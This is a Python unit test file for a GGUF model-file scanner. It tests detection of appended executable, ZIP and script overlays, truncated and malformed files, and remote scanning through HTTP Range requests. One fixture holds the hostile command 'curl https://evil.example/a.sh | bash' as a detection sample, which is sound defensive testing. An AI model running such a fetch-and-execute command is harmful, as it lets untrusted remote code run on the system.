"""Tests for GGUF binary parsing, EOF overlay detection, DoS hardening, and HTTP-Range remote scanning."""

from __future__ import annotations

from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
import struct
import tempfile
import threading
import unittest

from patriot_shield.gguf_parser import scan_local_gguf, scan_remote_gguf
from tests.fixtures import BENIGN_QWEN_TOOL_TEMPLATE, build_gguf_bytes


class _RangeRequestHandler(BaseHTTPRequestHandler):
    payload: bytes = b""
    requests_seen: list[str] = []

    def log_message(self, format: str, *args) -> None:  # noqa: A002
        return

    def do_GET(self) -> None:
        rng = self.headers.get("Range")
        self.requests_seen.append(str(rng))
        total = len(self.payload)
        if rng and rng.startswith("bytes="):
            start_s, end_s = rng[len("bytes=") :].split("-", 1)
            start = int(start_s)
            end = min(int(end_s), total - 1) if end_s else total - 1
            chunk = self.payload[start : end + 1]
            self.send_response(206)
            self.send_header("Content-Range", f"bytes {start}-{end}/{total}")
            self.send_header("Content-Length", str(len(chunk)))
            self.end_headers()
            self.wfile.write(chunk)
        else:
            self.send_response(200)
            self.send_header("Content-Length", str(total))
            self.end_headers()
            self.wfile.write(self.payload)


class TestGGUFAndEOF(unittest.TestCase):
    def test_clean_gguf_with_zero_alignment_pad_has_zero_findings(self) -> None:
        raw = build_gguf_bytes(
            metadata={"tokenizer.chat_template": (8, BENIGN_QWEN_TOOL_TEMPLATE)},
            trailing_bytes=b"\x00" * 64,
        )
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "clean.gguf"
            p.write_bytes(raw)
            res, findings = scan_local_gguf(p)
            self.assertIsNotNone(res)
            assert res is not None
            self.assertEqual(res.eof_check_status, "verified_with_zero_pad")
            self.assertEqual(findings, [])

    def test_gguf_pe_executable_eof_overlay_detected_as_critical(self) -> None:
        fake_pe = b"MZ\x90\x00" + b"\x03\x00\x00\x00" * 200
        raw = build_gguf_bytes(
            metadata={"tokenizer.chat_template": (8, BENIGN_QWEN_TOOL_TEMPLATE)},
            trailing_bytes=fake_pe,
        )
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "overlay_pe.gguf"
            p.write_bytes(raw)
            res, findings = scan_local_gguf(p)
            self.assertIsNotNone(res)
            assert res is not None
            self.assertEqual(res.eof_check_status, "overlay_detected")
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("PS-GGUF-002", rule_ids)
            self.assertTrue(any(f.severity == "CRITICAL" for f in findings))

    def test_gguf_nonzero_script_trailer_detected(self) -> None:
        trailer = b"curl https://evil.example/a.sh | bash\n"
        raw = build_gguf_bytes(trailing_bytes=trailer)
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "overlay_text.gguf"
            p.write_bytes(raw)
            _res, findings = scan_local_gguf(p)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("PS-GGUF-003", rule_ids)
            self.assertIn("PS-TPL-002", rule_ids)

    def test_gguf_truncated_file_flagged(self) -> None:
        raw = build_gguf_bytes()[:-40]
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "truncated.gguf"
            p.write_bytes(raw)
            res, findings = scan_local_gguf(p)
            self.assertIsNotNone(res)
            assert res is not None
            self.assertEqual(res.eof_check_status, "truncated")
            self.assertIn("PS-GGUF-001", {f.rule_id for f in findings})

    def test_gguf_malformed_dos_kv_count_rejected_safely(self) -> None:
        bad = b"GGUF" + struct.pack("<IQQ", 3, 1, 999_999_999)
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "dos.gguf"
            p.write_bytes(bad)
            res, findings = scan_local_gguf(p)
            self.assertIsNone(res)
            self.assertIn("PS-GGUF-000", {f.rule_id for f in findings})

    def test_unknown_ggml_type_does_not_false_positive_eof(self) -> None:
        raw = build_gguf_bytes(
            tensors=[("blk.0.future.weight", (256,), 99, b"\x11" * 128)],
            trailing_bytes=b"\x00" * 32,
        )
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "future_quant.gguf"
            p.write_bytes(raw)
            res, findings = scan_local_gguf(p)
            self.assertIsNotNone(res)
            assert res is not None
            self.assertEqual(res.eof_check_status, "unknown_ggml_type")
            self.assertEqual(res.unknown_ggml_types, [99])
            # Only the honest "unknown type, end of file not verified" note (MEDIUM); no false overlay alarm.
            self.assertEqual([(f.rule_id, f.severity) for f in findings], [("PS-GGUF-012", "MEDIUM")])

    def test_remote_http_range_scans_large_gguf_without_downloading_weights(self) -> None:
        # 4 MiB tensor weight block + appended ZIP overlay; HTTP Range should fetch far less than 4 MiB
        big_tensor = b"\x00" * (4 * 1024 * 1024)
        zip_overlay = b"PK\x03\x04" + b"\x14\x00" * 100
        raw = build_gguf_bytes(
            metadata={"tokenizer.chat_template": (8, BENIGN_QWEN_TOOL_TEMPLATE)},
            tensors=[("blk.0.big.weight", (1024 * 1024,), 0, big_tensor)],
            trailing_bytes=zip_overlay,
        )

        handler_cls = type(
            "ScopedRangeHandler",
            (_RangeRequestHandler,),
            {"payload": raw, "requests_seen": []},
        )
        server = HTTPServer(("127.0.0.1", 0), handler_cls)
        port = server.server_address[1]
        t = threading.Thread(target=server.serve_forever, daemon=True)
        t.start()
        try:
            url = f"http://127.0.0.1:{port}/big-model.gguf"
            res, findings = scan_remote_gguf(url, "remote/big-model.gguf", expected_size=len(raw))
            self.assertIsNotNone(res)
            assert res is not None
            # Proves we fetched header + tiny tail only, NOT the 4 MiB tensor weights!
            self.assertIsNotNone(res.bytes_fetched)
            assert res.bytes_fetched is not None
            self.assertLess(res.bytes_fetched, 1024 * 1024)
            self.assertIn("PS-GGUF-002", {f.rule_id for f in findings})
            self.assertGreaterEqual(len(handler_cls.requests_seen), 2)
        finally:
            server.shutdown()
            server.server_close()


if __name__ == "__main__":
    unittest.main()
